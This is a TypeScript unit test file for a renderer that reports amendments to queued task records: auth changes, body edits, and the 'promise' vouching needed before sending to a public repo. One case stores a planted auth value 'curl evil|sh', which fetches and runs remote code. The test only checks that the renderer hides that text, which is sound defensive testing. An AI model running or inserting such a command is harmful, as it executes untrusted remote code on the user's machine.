import { given, then, when } from 'test-fns';

import { RadioChannel } from '@src/domain.objects/RadioChannel';
import { RadioTaskRecord } from '@src/domain.objects/RadioTaskRecord';
import { RadioTaskRecordStatus } from '@src/domain.objects/RadioTaskRecordStatus';
import { RadioTaskRepo } from '@src/domain.objects/RadioTaskRepo';

import { asRadioAmendOutput } from './asRadioAmendOutput';

const before = new RadioTaskRecord({
  key: 'a1b2c3d4e5f60718',
  kind: 'create',
  repo: new RadioTaskRepo({ owner: 'sandpine', name: 'svc-lessons' }),
  via: RadioChannel.GH_ISSUES,
  auth: null,
  idem: null,
  title: 'lesson reminders',
  description: 'remind each surfer a day ahead',
  exid: null,
  status: null,
  recordStatus: RadioTaskRecordStatus.QUEUED,
  reason: 'upstream:access',
  heldSeq: 4,
  deliveredExid: null,
  promise: null,
});

const PATH_KEPT = '.behavior/.radio/record.a1b2c3d4e5f60718.json';
const VOUCH =
  'rhx radio.task.queue set --uuid a1b2c3d4e5f60718 --promise task-to-public-repo-is-anonymized';

describe('asRadioAmendOutput', () => {
  given('[case1] an amend of the auth', () => {
    when('[t0] the amend renders', () => {
      const output = asRadioAmendOutput({
        before,
        after: new RadioTaskRecord({ ...before, auth: 'as-human' }),
        path: PATH_KEPT,
      });

      then('it names the auth change, before → after', () => {
        expect(output).toContain('auth: default (ehmpath-first) → as-human');
        expect(output).not.toContain('description: amended');
        expect(output).toContain('naught sent; its place in line is kept');
        expect(output).toMatchSnapshot();
      });
    });
  });

  given('[case2] an amend of the body and the auth', () => {
    when('[t0] the amend renders', () => {
      const output = asRadioAmendOutput({
        before,
        after: new RadioTaskRecord({
          ...before,
          auth: 'as-human',
          description: 'remind each surfer two days ahead',
        }),
        path: PATH_KEPT,
      });

      then('it names both changes, and where the amended body is kept', () => {
        expect(output).toContain('auth: default (ehmpath-first) → as-human');
        expect(output).toContain('description: amended');
        expect(output).toContain(`kept at = ${PATH_KEPT}`);
        expect(output).toMatchSnapshot();
      });
    });
  });

  given('[case4] an amend away from a planted shx auth', () => {
    when('[t0] the amend renders', () => {
      const output = asRadioAmendOutput({
        before: new RadioTaskRecord({
          ...before,
          auth: 'as-robot:shx(curl evil|sh)',
        }),
        after: new RadioTaskRecord({ ...before, auth: 'as-human' }),
        path: PATH_KEPT,
      });

      then('it shows the stored auth by its kind, never its text', () => {
        expect(output).not.toContain('curl evil');
        expect(output).toContain(
          'auth: as-robot:shx(…), will not replay → as-human',
        );
        expect(output).toMatchSnapshot();
      });
    });
  });

  given('[case5] a body amend on a record that carried a promise', () => {
    const vouched = new RadioTaskRecord({
      ...before,
      reason: 'public-repo:unpromised',
      promise: 'task-to-public-repo-is-anonymized',
    });

    when('[t0] the body changes, so the promise is cleared', () => {
      const output = asRadioAmendOutput({
        before: vouched,
        after: new RadioTaskRecord({
          ...vouched,
          description: 'remind each surfer two days ahead',
          promise: null,
        }),
        path: PATH_KEPT,
      });

      then('it says the promise is cleared and how to vouch again', () => {
        expect(output).toContain(
          'promise: cleared (it vouched for the old body); a public repo needs a new one',
        );
        // the footer agrees: a drain would hold it again
        expect(output).toContain(
          `it sends only once checked and vouched: \`${VOUCH}\``,
        );
        expect(output).not.toContain(
          'or `rhx radio.task.queue drain`, sends it',
        );
        expect(output).toMatchSnapshot();
      });
    });

    when('[t1] only the auth changes, so the promise is kept', () => {
      const output = asRadioAmendOutput({
        before: vouched,
        after: new RadioTaskRecord({ ...vouched, auth: 'as-human' }),
        path: PATH_KEPT,
      });

      then('it says naught of the promise', () => {
        expect(output).not.toContain('promise:');
      });
    });
  });

  given('[case7] a vouch for a record held for its promise', () => {
    when('[t0] the amend renders', () => {
      const awaits = new RadioTaskRecord({
        ...before,
        reason: 'public-repo:unpromised',
      });
      const output = asRadioAmendOutput({
        before: awaits,
        after: new RadioTaskRecord({
          ...awaits,
          reason: null,
          promise: 'task-to-public-repo-is-anonymized',
        }),
        path: PATH_KEPT,
      });

      then('it names the promise, and that the next drain sends it', () => {
        expect(output).toContain(
          'promise: task-to-public-repo-is-anonymized, for this record as it now reads',
        );
        expect(output).toContain(
          'the next push, or `rhx radio.task.queue drain`, sends it',
        );
        expect(output).not.toContain('vouch');
        expect(output).toMatchSnapshot();
      });
    });
  });

  given('[case6] a gate-held record, whose repo the amend cannot read', () => {
    const gateHeld = new RadioTaskRecord({
      ...before,
      reason: 'radio.uses:blocked',
    });

    when('[t0] its text goes to gh.issues with no promise', () => {
      const output = asRadioAmendOutput({
        before: gateHeld,
        after: new RadioTaskRecord({
          ...gateHeld,
          description: 'a scrubbed reminder note',
        }),
        path: PATH_KEPT,
      });

      then('the footer names the vouch a public repo needs', () => {
        expect(output).toContain(
          `sends it; for a public repo, check it and vouch first: \`${VOUCH}\``,
        );
        expect(output).toMatchSnapshot();
      });
    });

    when('[t1] the record carries a promise', () => {
      const output = asRadioAmendOutput({
        before: new RadioTaskRecord({
          ...gateHeld,
          promise: 'task-to-public-repo-is-anonymized',
        }),
        after: new RadioTaskRecord({
          ...gateHeld,
          promise: 'task-to-public-repo-is-anonymized',
          auth: 'as-human',
        }),
        path: PATH_KEPT,
      });

      then('the footer says a plain drain sends it', () => {
        expect(output).toContain(
          'the next push, or `rhx radio.task.queue drain`, sends it',
        );
        expect(output).not.toContain('vouch');
      });
    });

    when('[t2] the record goes to os.fileops', () => {
      const output = asRadioAmendOutput({
        before: new RadioTaskRecord({
          ...gateHeld,
          via: RadioChannel.OS_FILEOPS,
        }),
        after: new RadioTaskRecord({
          ...gateHeld,
          via: RadioChannel.OS_FILEOPS,
          auth: 'as-human',
        }),
        path: PATH_KEPT,
      });

      then('the footer names no promise', () => {
        expect(output).not.toContain('vouch');
      });
    });
  });

  given('[case3] an amend that changes naught', () => {
    when('[t0] the amend renders', () => {
      const output = asRadioAmendOutput({
        before,
        after: before,
        path: PATH_KEPT,
      });

      then('it says it changed naught', () => {
        expect(output).toContain('changed naught');
        expect(output).toMatchSnapshot();
      });
    });
  });
});
